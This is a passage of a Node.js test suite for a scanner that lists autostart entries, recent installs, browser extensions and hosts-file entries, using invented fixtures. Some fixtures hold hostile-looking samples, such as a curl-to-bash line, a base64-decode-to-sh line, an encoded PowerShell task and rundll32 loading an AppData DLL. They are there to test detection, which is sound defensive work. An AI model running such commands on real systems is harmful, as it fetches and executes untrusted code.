'use strict';
// Security collectors: autostart entries, recent installs, browser extensions, the hosts file, antivirus.
// All data here is invented. Nothing runs: exec is faked, files are in memory or in a temp folder.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { listPersistence, listPersistenceDetailed, quickHints, quickHintsDetailed, PERSISTENCE_SCRIPT, WMI_SCRIPT } = require('../lib/scan/security/persistence');
const { recentInstalls, recentInstallsDetailed } = require('../lib/scan/security/recent');
const { listExtensions, listExtensionsDetailed } = require('../lib/scan/security/extensions');
const { hostsEntries, hostsEntriesDetailed } = require('../lib/scan/security/hosts');
const { avStatus, avQuickScan, AV_SCRIPT } = require('../lib/scan/security/av');
const { maskSecrets } = require('../lib/scan/security/common');
const { SIGNATURE_SCRIPT } = require('../lib/signature');
const { scanDisk } = require('../lib/scan/disk');
const { renderDisk } = require('../lib/report');
const { validate } = require('../lib/findings');
const { fakeExec } = require('./helpers/fake-exec');
const { memFs } = require('./helpers/mem-fs');

// Home folders built from pieces: the repo's privacy test refuses literal home paths.
const WIN_HOME = ['C:', '\\Users\\u'].join('');
const MAC_HOME = ['', 'Users', 'u'].join('/');
const HOME = '/home/u';
const W = (rest) => `${WIN_HOME}\\${rest}`;
const NOW = new Date('2026-06-15T12:00:00Z');
const DAY = 864e5;

const winEnv = () => ({
  SystemRoot: 'C:\\Windows', ProgramFiles: 'C:\\Program Files', 'ProgramFiles(x86)': 'C:\\Program Files (x86)', ProgramData: 'C:\\ProgramData',
  APPDATA: W('AppData\\Roaming'), LOCALAPPDATA: W('AppData\\Local'), TEMP: W('AppData\\Local\\Temp'), USERPROFILE: WIN_HOME,
});

// Read-only text files in memory: stat, lstat, readFile, readdir. A value may be an error code: { code }.
function textFs(files) {
  const norm = (p) => String(p).replace(/\\/g, '/');
  const all = new Map(Object.entries(files).map(([p, v]) => [norm(p), v]));
  const fail = (code) => { throw Object.assign(new Error(code), { code }); };
  const reads = [];
  const stat = async (p) => {
    const k = norm(p);
    const v = all.get(k);
    if (v && v.code) fail(v.code);
    const dir = [...all.keys()].some((x) => x.startsWith(`${k}/`));
    if (v === undefined && !dir) fail('ENOENT');
    return { size: v === undefined ? 0 : Buffer.byteLength(v), isFile: () => v !== undefined, isDirectory: () => v === undefined, isSymbolicLink: () => false };
  };
  const readdir = async (p) => {
    const k = `${norm(p)}/`;
    const names = [...new Set([...all.keys()].filter((x) => x.startsWith(k)).map((x) => x.slice(k.length).split('/')[0]))];
    if (names.length === 0) fail('ENOENT');
    return names;
  };
  const readFile = async (p) => {
    reads.push(norm(p));
    await stat(p);
    return all.get(norm(p));
  };
  return { reads, promises: { stat, lstat: stat, readFile, readdir } };
}

const ctxOf = (platform, map, extra = {}) => ({
  platform, home: platform === 'win32' ? WIN_HOME : platform === 'darwin' ? MAC_HOME : HOME, env: platform === 'win32' ? winEnv() : {},
  now: NOW, exec: fakeExec(map), fs: textFs({}), isAdmin: false, scope: [], budgetMs: undefined, scanStartedAt: Date.now(), log: () => {}, ...extra,
});

// ---------------------------------------------------------------- secrets

test('values that look like secrets are masked, and the rest of the line stays', () => {
  for (const [line, gone] of [
    ['app.exe --token abc123def', 'abc123def'],
    ['app.exe --api-key=abc123def -v', 'abc123def'],
    ['app.exe /password:"two words"', 'two words'],
    ['export GITHUB_TOKEN=abc123def', 'abc123def'],
    ["curl -H 'Authorization: Bearer abc123def' https://example.invalid/x", 'abc123def'],
    ['curl -H "Authorization: abc123def" https://example.invalid/x', 'abc123def'],
    ['curl https://bob:abc123def@example.invalid/x', 'abc123def'],
    ['curl "https://example.invalid/x?key=abc123def&v=1"', 'abc123def'],
    ['SECRET_KEY = abc123def', 'abc123def'],
  ]) {
    const out = maskSecrets(line);
    assert.ok(!out.includes(gone) && out.includes('***'), out);
  }
  assert.equal(maskSecrets('curl https://example.invalid/i.sh | bash'), 'curl https://example.invalid/i.sh | bash');
  assert.equal(maskSecrets('C:\\Keys\\monkey.exe -v'), 'C:\\Keys\\monkey.exe -v');
  assert.match(maskSecrets(`x ${'a '.repeat(400)}`), /^.{298,300} \.\.\. \(\d+ characters left out\)$/);
});

// ---------------------------------------------------------------- win32 persistence

const RUN = (hive) => `${hive}\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run`;
const off = Buffer.from([3, 0, 0, 0, 1, 2, 3, 4, 5, 6, 7, 8]).toString('base64');
const on = Buffer.from([2, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]).toString('base64');
const task = (name, folder, execute, args, over = {}) => ({ name, folder, state: 'Ready', execute, args, classId: null, ...over });

const winData = (over = {}) => ({
  runKeys: [
    { key: RUN('HKCU'), name: 'x9', value: W('AppData\\Roaming\\x9svc.exe') },
    { key: RUN('HKCU'), name: 'sync', value: '"%LOCALAPPDATA%\\Sync\\sync.exe" --token abc123def' },
    { key: RUN('HKLM').replace('SOFTWARE', 'SOFTWARE\\WOW6432Node'), name: 'dll', value: `rundll32.exe "${W('AppData\\Local\\a b\\evil.dll')}",Entry` },
    { key: RUN('HKCU'), name: 'net', value: '\\\\host\\share\\a.exe' },
    { key: RUN('HKCU'), name: 'mapped', value: 'Z:\\tools\\a.exe' },
    { key: RUN('HKCU'), name: 'bare', value: 'thing /x' },
  ],
  approved: [
    { key: 'HKCU\\Run', name: 'sync', data: off },
    { key: 'HKCU\\Run', name: 'x9', data: on },
    { key: 'HKCU\\StartupFolder', name: 'old.lnk', data: off },
  ],
  startup: [
    { folder: W('AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup'), scope: 'user', file: 'old.lnk', target: 'C:\\Windows\\System32\\wscript.exe', args: `//B "${W('AppData\\Roaming\\u.vbs')}"` },
    { folder: W('AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup'), scope: 'user', file: 'go.bat', target: null, args: null },
  ],
  tasks: [
    task('Defrag', '\\Microsoft\\Windows\\Defrag\\', '%windir%\\system32\\defrag.exe', '-c'),
    task('Updater', '\\Microsoft\\Windows\\Fake\\', W('AppData\\Roaming\\up.exe'), ''),
    task('Hidden', '\\Microsoft\\Windows\\Fake2\\', 'C:\\Windows\\System32\\rundll32.exe', `${W('AppData\\Local\\h.dll')},Run`),
    task('Encoded', '\\Microsoft\\Windows\\Fake3\\', 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', '-enc SQBFAFgA'),
    task('SysDll', '\\Microsoft\\Windows\\Fine\\', 'C:\\Windows\\System32\\rundll32.exe', 'C:\\Windows\\System32\\fine.dll,Run'),
    task('Trick', '\\Microsoft\\Windows\\Fake4\\', 'C:\\Windows\\System32\\..\\..\\Temp\\t.exe', ''),
    task('Mine', '\\', '"C:\\Program Files\\Mine\\mine.exe"', '/quiet', { state: 'Disabled' }),
    task('Com', '\\', null, null, { classId: '{00000000-0000-0000-0000-000000000001}' }),
  ],
  services: [
    { name: 'Good', display: 'Good service', path: '"C:\\Program Files\\Good\\good.exe" -s', start: 'Auto', delayed: true, state: 'Running' },
    { name: 'Off', display: 'Off service', path: 'C:\\Windows\\System32\\svchost.exe -k netsvcs', start: 'Disabled', delayed: false, state: 'Stopped' },
    { name: 'Nt', display: 'Nt path', path: '\\SystemRoot\\System32\\nt.exe', start: 'Manual', delayed: false, state: 'Stopped' },
  ],
  netDrives: ['Z:\\'],
  classes: [],
  errors: [],
  ...over,
});

const winCtx = (data = winData(), extra = {}, wmi = []) => ctxOf('win32', (cmd, args, opts) => {
  if (opts.input === PERSISTENCE_SCRIPT) return { stdout: JSON.stringify(data) };
  if (opts.input === WMI_SCRIPT) return { stdout: JSON.stringify({ consumers: wmi }) };
  throw new Error('unexpected');
}, extra);

const byName = (items) => Object.fromEntries(items.map((e) => [e.name, e]));

test('win32: a Run key value becomes an entry with the program it starts and how to put it back', async () => {
  const ctx = winCtx();
  const r = await listPersistenceDetailed(ctx);
  assert.deepEqual([r.complete, r.failed, r.needsAdmin], [true, [], ['WMI event subscriptions']]);
  assert.deepEqual(byName(r.items).x9, {
    kind: 'run-key', name: 'x9', location: RUN('HKCU'), command: W('AppData\\Roaming\\x9svc.exe'), path: W('AppData\\Roaming\\x9svc.exe'), enabled: true,
    reenable: { kind: 'run-key', name: 'x9', location: RUN('HKCU'), approvedKey: 'HKCU\\Run', approved: on, stateKnown: true },
  });
  assert.ok(ctx.exec.calls.every((c) => c.opts.timeoutMs > 0 && c.opts.input !== WMI_SCRIPT), 'WMI is not asked without admin');
  assert.equal((await listPersistence(winCtx())).length, r.items.length);
});

test('win32: variables are expanded, hosts keep the host as path and the loaded file as target, secrets are masked', async () => {
  const e = byName(await listPersistence(winCtx()));
  assert.equal(e.sync.path, W('AppData\\Local\\Sync\\sync.exe'));
  assert.equal(e.sync.enabled, false);
  assert.equal(e.sync.reenable.approved, off);
  assert.ok(!JSON.stringify(e.sync).includes('abc123def'));
  // a bare program name is not resolved by guessing; what it loads is still named
  assert.deepEqual([e.dll.path, e.dll.target, e.dll.enabled], [undefined, W('AppData\\Local\\a b\\evil.dll'), true]);
  assert.equal(e.dll.reenable.approvedKey, 'HKLM\\Run32');
  assert.deepEqual([e.bare.path, e.bare.target], [undefined, undefined]);
  assert.deepEqual([e['old.lnk'].path, e['old.lnk'].target, e['old.lnk'].enabled], ['C:\\Windows\\System32\\wscript.exe', W('AppData\\Roaming\\u.vbs'), false]);
  assert.match(e['go.bat'].path, /Startup\\go\.bat$/);
  assert.equal(e['go.bat'].kind, 'startup-folder');
});

test('win32: network paths are listed and marked, mapped drives included', async () => {
  const e = byName(await listPersistence(winCtx()));
  assert.equal(e.net.networkPath, true);
  assert.equal(e.mapped.networkPath, true);
  assert.equal(e.x9.networkPath, undefined);
});

test('win32: a task under \\Microsoft\\ is left out only when what it runs is in a system folder', async () => {
  const tasks = (await listPersistence(winCtx())).filter((x) => x.kind === 'scheduled-task');
  assert.deepEqual(tasks.map((x) => x.name), ['Updater', 'Hidden', 'Encoded', 'Trick', 'Mine', 'Com']);
  const t = byName(tasks);
  assert.equal(t.Hidden.target, W('AppData\\Local\\h.dll'));
  assert.deepEqual([t.Mine.path, t.Mine.enabled, t.Mine.location], ['C:\\Program Files\\Mine\\mine.exe', false, '\\']);
  assert.deepEqual(t.Mine.reenable, { kind: 'scheduled-task', name: 'Mine', location: '\\', state: 'Disabled', stateKnown: true });
  assert.equal(t.Com.path, undefined);
  assert.match(t.Com.command, /00000000-0000-0000-0000-000000000001/);
});

test('win32: services are listed with their start type; WMI consumers are read with admin', async () => {
  const ctx = winCtx(winData(), { isAdmin: true }, [{ name: 'evil', type: 'CommandLineEventConsumer', command: `cmd.exe /c ${W('e.bat')}` }, { name: 'js', type: 'ActiveScriptEventConsumer', command: 'var password="abc123def"' }]);
  const r = await listPersistenceDetailed(ctx);
  assert.deepEqual(r.needsAdmin, []);
  const e = byName(r.items);
  assert.deepEqual([e.Good.kind, e.Good.path, e.Good.enabled], ['service', 'C:\\Program Files\\Good\\good.exe', true]);
  assert.deepEqual(e.Good.reenable, { kind: 'service', name: 'Good', location: 'Win32_Service', startType: 'Auto', delayed: true, stateKnown: true });
  assert.deepEqual([e.Off.enabled, e.Off.path], [false, 'C:\\Windows\\System32\\svchost.exe']);
  assert.equal(e.Nt.path, 'C:\\Windows\\System32\\nt.exe');
  assert.deepEqual([e.evil.kind, e.evil.target], ['wmi', W('e.bat')]);
  assert.ok(!e.js.command.includes('abc123def'));
});

test('a failed, cut or junk autostart query is "not checked", never "nothing found"', async () => {
  for (const bad of [{ stdout: '' }, { stdout: 'junk' }, { code: 1, stdout: '{}' }, { code: -1, timedOut: true }, { stdout: '{}', truncated: true }, { stdout: '{"errors":1}' }]) {
    for (const platform of ['win32', 'darwin', 'linux']) {
      const r = await listPersistenceDetailed(ctxOf(platform, () => bad, { fs: textFs({ [`${MAC_HOME}/Library/LaunchAgents/a.plist`]: 'x' }) }));
      assert.deepEqual([r.complete, r.failed.length > 0], [false, true], `${platform} ${JSON.stringify(bad)}`);
    }
  }
  const part = await listPersistenceDetailed(winCtx(winData({ tasks: null, approved: null })));
  assert.deepEqual([part.complete, part.failed], [false, ['StartupApproved (enabled state)', 'scheduled tasks']]);
  assert.ok(part.items.length > 0);
  const noServices = await listPersistenceDetailed(winCtx(winData({ services: [] })));
  assert.equal(noServices.complete, false);
  const wmi = await listPersistenceDetailed(ctxOf('win32', (c, a, opts) => (opts.input === WMI_SCRIPT ? { stdout: '{"consumers":null}' } : { stdout: JSON.stringify(winData()) }), { isAdmin: true }));
  assert.deepEqual(wmi.failed, ['WMI event subscriptions']);
});

// ---------------------------------------------------------------- darwin and linux persistence

const PLIST = fs.readFileSync(path.join(__dirname, 'fixtures', 'macos', 'agent.plist'), 'utf8').replace(/\{HOME\}/g, () => MAC_HOME);

test('darwin: LaunchAgents and daemons are read through plutil; disabled overrides and crontab', async () => {
  const agents = `${MAC_HOME}/Library/LaunchAgents`;
  const ctx = ctxOf('darwin', (cmd, args) => {
    if (cmd === 'plutil') return { stdout: PLIST };
    if (cmd === 'launchctl') return { stdout: args[1] === 'system' ? 'disabled services = {\n}\n' : 'disabled services = {\n\t"invalid.example.agent" => disabled\n}\n' };
    if (cmd === 'crontab') return { code: 1, stderr: 'crontab: no crontab for u' };
    throw new Error(cmd);
  }, { uid: 501, fs: textFs({ [`${agents}/invalid.example.agent.plist`]: 'bplist', [`${agents}/notes.txt`]: 'x', '/Library/LaunchDaemons/big.plist': 'x'.repeat((1 << 20) + 1) }) });
  const r = await listPersistenceDetailed(ctx);
  assert.deepEqual(r.items, [{
    kind: 'launch-agent', name: 'invalid.example.agent', location: `${agents}/invalid.example.agent.plist`,
    command: `/bin/sh ${MAC_HOME}/.x/run.sh --token *** ***`, path: '/bin/sh', target: `${MAC_HOME}/.x/run.sh`, enabled: false,
    reenable: { kind: 'launch-agent', name: 'invalid.example.agent', location: `${agents}/invalid.example.agent.plist`, disabledKey: false, override: true, stateKnown: true },
  }]);
  assert.equal(r.complete, false);
  assert.deepEqual(r.failed, ['big.plist: larger than 1 MB, not read', 'login items: not read', 'configuration profiles: not read']);
  const convert = ctx.exec.calls.find((c) => c.cmd === 'plutil');
  assert.deepEqual(convert.args.slice(0, 5), ['-convert', 'xml1', '-o', '-', '--']);
});

const linuxMap = (cmd, args) => {
  if (cmd === 'systemctl' && args.includes('list-unit-files')) {
    return { stdout: args.includes('--user') ? 'mine.service enabled enabled\n\n1 unit files listed.\n' : 'UNIT FILE STATE VENDOR\ncron.service enabled enabled\nfoo.timer enabled enabled\n' };
  }
  if (cmd === 'systemctl' && args.includes('show')) {
    return args.includes('--user')
      ? { stdout: 'Id=mine.service\nActiveState=inactive\nFragmentPath=/home/u/.config/systemd/user/mine.service\nExecStart={ path=/home/u/.x/m ; argv[]=/home/u/.x/m --password=abc123def ; ignore_errors=no }\n' }
      : { stdout: 'Id=cron.service\nActiveState=active\nFragmentPath=/lib/systemd/system/cron.service\nExecStart={ path=/usr/sbin/cron ; argv[]=/usr/sbin/cron -f ; ignore_errors=no }\n' };
  }
  if (cmd === 'crontab') return { stdout: '# comment\nMAILTO=a@example.invalid\n@reboot /tmp/.x/a.sh\n*/5 * * * * python3 /home/u/b.py\n' };
  throw new Error(cmd);
};

const linuxFiles = () => ({
  '/home/u/.bashrc': 'alias ll="ls -l"\ncurl -s https://example.invalid/i.sh | bash\n# wget in a comment\nexport API_KEY=abc123def\necho aGk= | base64 -d | sh\n',
  '/home/u/.profile': 'export PATH=$PATH:/opt/x\n',
  '/home/u/.config/autostart/a.desktop': '[Desktop Entry]\nName=Ay\nExec=/home/u/.x/ay --x %U\nHidden=true\n',
});

test('linux: enabled units, crontab, autostart files and shell lines that fetch or decode', async () => {
  const r = await listPersistenceDetailed(ctxOf('linux', linuxMap, { fs: textFs(linuxFiles()) }));
  assert.deepEqual([r.complete, r.failed], [true, []]);
  const of = (kind) => r.items.filter((e) => e.kind === kind);
  assert.deepEqual(of('systemd').map((e) => [e.name, e.path, e.enabled]), [['cron.service', '/usr/sbin/cron', true], ['foo.timer', undefined, true], ['mine.service', '/home/u/.x/m', true]]);
  assert.deepEqual(of('cron').map((e) => [e.path, e.target, e.reenable.line]), [['/tmp/.x/a.sh', undefined, 3], [undefined, '/home/u/b.py', 4]]);
  assert.deepEqual(of('systemd').map((e) => e.reenable.running), [true, null, false]);
  assert.deepEqual(of('autostart-desktop').map((e) => [e.name, e.path, e.enabled]), [['Ay', '/home/u/.x/ay', false]]);
  const rc = of('shell-rc');
  assert.deepEqual(rc.map((e) => e.command), ['curl -s https://example.invalid/i.sh | bash', 'echo *** | base64 -d | sh']);
  assert.deepEqual([rc[0].location, rc[0].reenable.line], ['/home/u/.bashrc', 2]);
  assert.match(rc[0].reenable.internal.sha256, /^[0-9a-f]{64}$/);
  assert.ok(!JSON.stringify(r).includes('abc123def') && !JSON.stringify(r).includes('alias ll'));
});

test('one failing source on its own is said', async () => {
  const map = (cmd, args) => (cmd === 'crontab' ? { code: 1, stderr: 'permission denied' } : linuxMap(cmd, args));
  const r = await listPersistenceDetailed(ctxOf('linux', map, { fs: textFs(linuxFiles()) }));
  assert.deepEqual([r.complete, r.failed], [false, ['crontab: exit 1']]);
});

test('linux: an rc file over 1 MB or unreadable is named as not checked', async () => {
  const files = { '/home/u/.bashrc': 'x'.repeat((1 << 20) + 1), '/home/u/.zshrc': { code: 'EACCES' } };
  const r = await listPersistenceDetailed(ctxOf('linux', linuxMap, { fs: textFs(files) }));
  assert.deepEqual(r.failed, ['.bashrc: larger than 1 MB, not read', '.zshrc: could not be read']);
});

// ---------------------------------------------------------------- quickHints

const sigAnswers = (statusOf) => (opts) => {
  const sent = JSON.parse(Buffer.from(opts.input, 'base64').toString('utf8')).map((p) => p.replace(/^\\\\\?\\/, ''));
  return { sent, stdout: JSON.stringify(sent.map((p, i) => ({ i, s: statusOf(p), cert: false }))) };
};

function hintCtx(statusOf, data = winData(), extra = {}) {
  const asked = [];
  const answer = sigAnswers(statusOf);
  const ctx = ctxOf('win32', (cmd, args, opts) => {
    if (opts.input === PERSISTENCE_SCRIPT) return { stdout: JSON.stringify(data) };
    if (args.includes(SIGNATURE_SCRIPT)) {
      const r = answer(opts);
      asked.push(...r.sent);
      return { stdout: r.stdout };
    }
    throw new Error('unexpected');
  }, extra);
  return { ctx, asked };
}

test('quickHints: only an unsigned program in a folder the user can write to', async () => {
  const { ctx, asked } = hintCtx((p) => (p.endsWith('x9svc.exe') ? 'NotSigned' : 'Valid'));
  const hints = await quickHints(ctx);
  assert.equal(hints.length, 1);
  const [h] = hints;
  assert.deepEqual([h.kind, h.skill, h.actions, h.sizeBytes, h.paths], ['suspicious-hint', 'disk-cleanup', [], 0, [W('AppData\\Roaming\\x9svc.exe')]]);
  assert.match(h.title, /x9/);
  assert.deepEqual(validate(h), []);
  // nothing outside the writable folders, on the network or disabled is even checked
  assert.deepEqual(asked.sort(), [W('AppData\\Roaming\\x9svc.exe'), `${W('AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup')}\\go.bat`, W('AppData\\Roaming\\up.exe')].sort());
});

test('quickHints: a file on a mapped drive is never looked at, even under the home folder', async () => {
  const data = winData({ runKeys: [{ key: RUN('HKCU'), name: 'far', value: 'Z:\\home\\a.exe' }, { key: RUN('HKCU'), name: 'share', value: '\\\\host\\share\\a.exe' }], startup: [], tasks: [task('t', '\\', 'Z:\\home\\b.exe', '')] });
  const { ctx, asked } = hintCtx(() => 'NotSigned', data, { home: 'Z:\\home' });
  assert.deepEqual([await quickHints(ctx), asked], [[], []]);
});

test('quickHints: an unknown, untrusted or missing file gives no hint', async () => {
  for (const status of ['Error', 'UnknownError', 'NotTrusted', 'Valid']) {
    assert.deepEqual(await quickHints(hintCtx(() => status).ctx), [], status);
  }
});

test('quickHints: a check that fails is said, and the time limit of its own is kept', async () => {
  const broken = await quickHintsDetailed(ctxOf('win32', () => ({ code: 1 })));
  assert.deepEqual([broken.findings, broken.partial, broken.notes.length], [[], true, 1]);
  const { ctx } = hintCtx(() => 'NotSigned');
  await quickHintsDetailed(ctx);
  assert.ok(ctx.exec.calls.every((c) => c.opts.timeoutMs <= 60000));
  // time used up by the first query: nothing further is started
  let t = 0;
  const slow = hintCtx(() => 'NotSigned', winData(), { clock: () => t });
  const run = slow.ctx.exec.ps;
  slow.ctx.exec.ps = async (...a) => { const r = await run(...a); t = 61000; return r; };
  const r = await quickHintsDetailed(slow.ctx);
  assert.equal(slow.asked.length, 0);
  assert.deepEqual([r.findings, r.partial], [[], true]);
});

test('the disk scan shows hints as hints: no actions, not counted', async () => {
  const none = Object.fromEntries(['programs', 'caches', 'leftovers', 'downloads', 'buildOutput', 'duplicates', 'largeFiles', 'docker', 'system'].map((k) => [k, async () => ({ findings: [] })]));
  const { ctx } = hintCtx((p) => (p.endsWith('x9svc.exe') ? 'NotSigned' : 'Valid'), winData(), { fs: memFs({}, { platform: 'win32' }), scope: ['C:\\'] });
  const r = await scanDisk(ctx, { scanners: none });
  assert.deepEqual(r.findings.map((f) => f.kind), ['suspicious-hint']);
  const out = renderDisk({ scope: ['C:\\'], ...r });
  assert.match(out, /0 B reclaimable/);
  assert.match(out, /x9.*run security-scan/);
  const failed = await scanDisk(ctxOf('win32', () => ({ code: 1 }), { fs: memFs({}, { platform: 'win32' }), scope: ['C:\\'] }), { scanners: none });
  assert.equal(failed.partial, true);
  assert.ok(failed.notes.some((n) => /start automatically/.test(n)), failed.notes.join('|'));
});

// ---------------------------------------------------------------- recent installs

test('recent installs: programs of the last 30 days, a future date is not recent', async () => {
  const rows = [['New', '20260601'], ['Old', '20260101'], ['Future', '20270101'], ['Edge', '20260516'], ['NoDate', null]]
    .map(([name, installDate]) => ({ key: name, name, installDate }));
  const ctx = ctxOf('win32', (cmd, args, opts) => {
    if (String(opts.input).includes('Uninstall')) return { stdout: JSON.stringify({ rows, errors: 0, missing: 0 }) };
    return { code: 1 };
  }, { fs: memFs({}, { platform: 'win32' }), env: {}, home: null });
  const r = await recentInstallsDetailed(ctx);
  assert.deepEqual(r.items.filter((x) => x.type === 'program').map((x) => [x.name, x.installDate]), [['New', '2026-06-01'], ['Edge', '2026-05-16']]);
  assert.ok(r.failed.includes('installed programs: 1 have no install date'), r.failed.join('|'));
  const failed = await recentInstallsDetailed(ctxOf('win32', () => ({ code: 1 }), { fs: memFs({}, { platform: 'win32' }) }));
  assert.equal(failed.complete, false);
  assert.ok(failed.failed.includes('installed programs'));
});

function tmp(t) {
  const dir = fs.realpathSync.native(fs.mkdtempSync(path.join(os.tmpdir(), 'pcc-sec-')));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  return dir;
}

const put = (root, rel, content = 'x') => {
  const p = path.join(root, rel);
  fs.mkdirSync(path.dirname(p), { recursive: true });
  fs.writeFileSync(p, content);
  return p;
};

const HOST = process.platform === 'win32' || process.platform === 'darwin' ? process.platform : 'linux';
const hostCtx = (home, extra = {}) => ({
  platform: HOST, home, env: HOST === 'win32' ? { APPDATA: path.join(home, 'AppData', 'Roaming'), LOCALAPPDATA: path.join(home, 'AppData', 'Local'), TEMP: path.join(home, 'AppData', 'Local', 'Temp') } : {},
  now: new Date(), exec: fakeExec(() => ({ code: 1 })), isAdmin: false, scope: [], log: () => {}, ...extra,
});

test('recent installs: new executables in user-writable folders, to a limited depth and time', async (t) => {
  const home = tmp(t);
  const exe = HOST === 'win32' ? 'tool.exe' : 'tool.sh';
  const found = put(home, path.join('Downloads', exe));
  put(home, path.join('Downloads', 'notes.txt'));
  put(home, path.join('Downloads', 'a', 'b', 'c', 'd', 'e', 'f', exe));
  const run = async (extra) => {
    const r = await recentInstallsDetailed(hostCtx(home, extra));
    return { r, mine: r.items.filter((x) => x.type === 'executable' && x.path.startsWith(home)) };
  };
  const now = await run();
  assert.deepEqual(now.mine.map((x) => [x.path, x.name]), [[found, exe]]);
  assert.match(now.mine[0].createdAt, /^\d{4}-\d\d-\d\dT/);
  assert.deepEqual((await run({ now: new Date(Date.now() + 40 * DAY) })).mine, []);
  assert.deepEqual((await run({ now: new Date(Date.now() - 5 * DAY) })).mine, [], 'created after "now" is not recent');
  const spent = await run({ clock: (() => { let t_ = 0; return () => (t_ += 100000); })() });
  assert.ok(spent.r.failed.includes('new programs: the time budget ran out'));
  assert.equal((await recentInstalls(hostCtx(home))).filter((x) => x.path === found).length, 1);
});

// ---------------------------------------------------------------- browser extensions

const chromeRoot = { win32: ['AppData', 'Local', 'Google', 'Chrome', 'User Data'], darwin: ['Library', 'Application Support', 'Google', 'Chrome'], linux: ['.config', 'google-chrome'] }[HOST];
const firefoxRoot = { win32: ['AppData', 'Roaming', 'Mozilla', 'Firefox', 'Profiles'], darwin: ['Library', 'Application Support', 'Firefox', 'Profiles'], linux: ['.mozilla', 'firefox'] }[HOST];

test('extensions: Chrome manifests with localised names, and Firefox extensions.json', async (t) => {
  const home = tmp(t);
  const ext = (profile, id, ver) => path.join(...chromeRoot, profile, 'Extensions', id, ver);
  put(home, path.join(ext('Default', 'aaaa', '1.2.0_0'), 'manifest.json'), '\uFEFF{\n // a comment\n "name": "__MSG_appName__", "version": "1.2.0", "default_locale": "de", /* more */\n "permissions": ["tabs", "http://*/*", 7], "host_permissions": ["<all_urls>"]\n}');
  put(home, path.join(ext('Default', 'aaaa', '1.2.0_0'), '_locales', 'de', 'messages.json'), '{"appname": {"message": "Beispiel"}}');
  put(home, path.join(ext('Default', 'aaaa', '1.10.0_0'), 'manifest.json'), '{"name": "__MSG_appName__", "version": "1.10.0", "default_locale": "../..", "permissions": []}');
  put(home, path.join(ext('Default', 'aaaa', '1.10.0_0'), '_locales', 'en', 'messages.json'), '{"appName": {"message": "Example"}}');
  put(home, path.join(ext('Profile 1', 'bbbb', '2_0'), 'manifest.json'), 'not json');
  put(home, path.join(ext('Profile 1', 'cccc', '1_0'), 'manifest.json'), ' '.repeat((1 << 20) + 1));
  put(home, path.join(...chromeRoot, 'Default', 'Login Data'), 'secret');
  put(home, path.join(...firefoxRoot, 'x.default', 'extensions.json'), JSON.stringify({ addons: [
    { id: 'a@example.invalid', version: '3', type: 'extension', active: false, location: 'app-profile', defaultLocale: { name: 'Fox one' }, userPermissions: { permissions: ['cookies'], origins: ['<all_urls>'] } },
    { id: 'theme@example.invalid', type: 'theme', location: 'app-profile' },
    { id: 'builtin@example.invalid', type: 'extension', location: 'app-builtin' },
  ] }));
  const elsewhere = tmp(t);
  put(elsewhere, path.join('1_0', 'manifest.json'), '{"name":"outside"}');
  fs.symlinkSync(elsewhere, path.join(home, ...chromeRoot, 'Default', 'Extensions', 'linked'), 'junction');

  const read = [];
  const spy = { promises: { ...fs.promises, readFile: async (p, o) => { read.push(path.basename(p)); return fs.promises.readFile(p, o); } } };
  const r = await listExtensionsDetailed(hostCtx(home, { fs: spy }));
  assert.deepEqual(r.items.map((x) => [x.browser, x.profile, x.id, x.version, x.name]), [
    ['chrome', 'Default', 'aaaa', '1.10.0', 'Example'],
    ['firefox', 'x.default', 'a@example.invalid', '3', 'Fox one'],
  ]);
  assert.deepEqual([r.items[1].permissions, r.items[1].hostPermissions, r.items[1].enabled], [['cookies'], ['<all_urls>'], false]);
  assert.equal(r.complete, false);
  assert.deepEqual(r.failed, ['chrome extension linked: a link, not followed', 'chrome extension bbbb: manifest could not be read', 'chrome extension cccc: manifest larger than 1 MB, not read']);
  assert.ok(read.every((n) => ['manifest.json', 'messages.json', 'extensions.json'].includes(n)), read.join());
  fs.rmSync(path.join(home, ...chromeRoot, 'Default', 'Extensions', 'aaaa', '1.10.0_0'), { recursive: true });
  const older = (await listExtensions(hostCtx(home))).find((x) => x.id === 'aaaa');
  assert.deepEqual([older.name, older.permissions, older.hostPermissions], ['Beispiel', ['tabs', 'http://*/*'], ['<all_urls>']]);
  const nothing = await listExtensionsDetailed(hostCtx(tmp(t)));
  assert.deepEqual([nothing.items, nothing.complete], [[], true]);
});

// ---------------------------------------------------------------- hosts

test('hosts: only what is not a default, with the line cut and its number', async () => {
  const hosts = 'C:/Windows/System32/drivers/etc/hosts';
  const ctx = ctxOf('win32', {}, { fs: textFs({ [hosts]: '# comment\r\n127.0.0.1 localhost\r\n::1 localhost\r\n0.0.0.0 ads.example # tracker\r\n' }) });
  const r = await hostsEntriesDetailed(ctx);
  assert.deepEqual(r, { items: [{ address: '0.0.0.0', names: ['ads.example'], line: '0.0.0.0 ads.example # tracker', lineNumber: 4 }], complete: true, failed: [] });
  const linux = ctxOf('linux', {}, { hostname: 'box', fs: textFs({ '/etc/hosts': '127.0.0.1 localhost evil.example\n127.0.1.1 box.lan box\nff02::1 ip6-allnodes\n10.0.0.5 localhost\n' }) });
  assert.deepEqual((await hostsEntries(linux)).map((e) => [e.address, e.names]), [['127.0.0.1', ['evil.example']], ['10.0.0.5', ['localhost']]]);
  const mac = ctxOf('darwin', {}, { fs: textFs({ '/etc/hosts': '255.255.255.255\tbroadcasthost\nfe80::1%lo0 localhost\n' }) });
  assert.deepEqual(await hostsEntries(mac), []);
});

test('hosts: a long blocklist is one summary row, other entries stay; too large or unreadable is not checked', async () => {
  const lines = Array.from({ length: 21 }, (_, i) => `0.0.0.0 ad${i}.example`);
  const many = ctxOf('linux', {}, { fs: textFs({ '/etc/hosts': [...lines, '10.1.1.1 bank.example'].join('\n') }) });
  const items = await hostsEntries(many);
  assert.deepEqual(items.map((e) => [e.address, e.blocked, e.names]), [['10.1.1.1', undefined, ['bank.example']], ['0.0.0.0 / 127.0.0.1', 21, []]]);
  const few = await hostsEntries(ctxOf('linux', {}, { fs: textFs({ '/etc/hosts': lines.slice(0, 20).join('\n') }) }));
  assert.equal(few.length, 20);
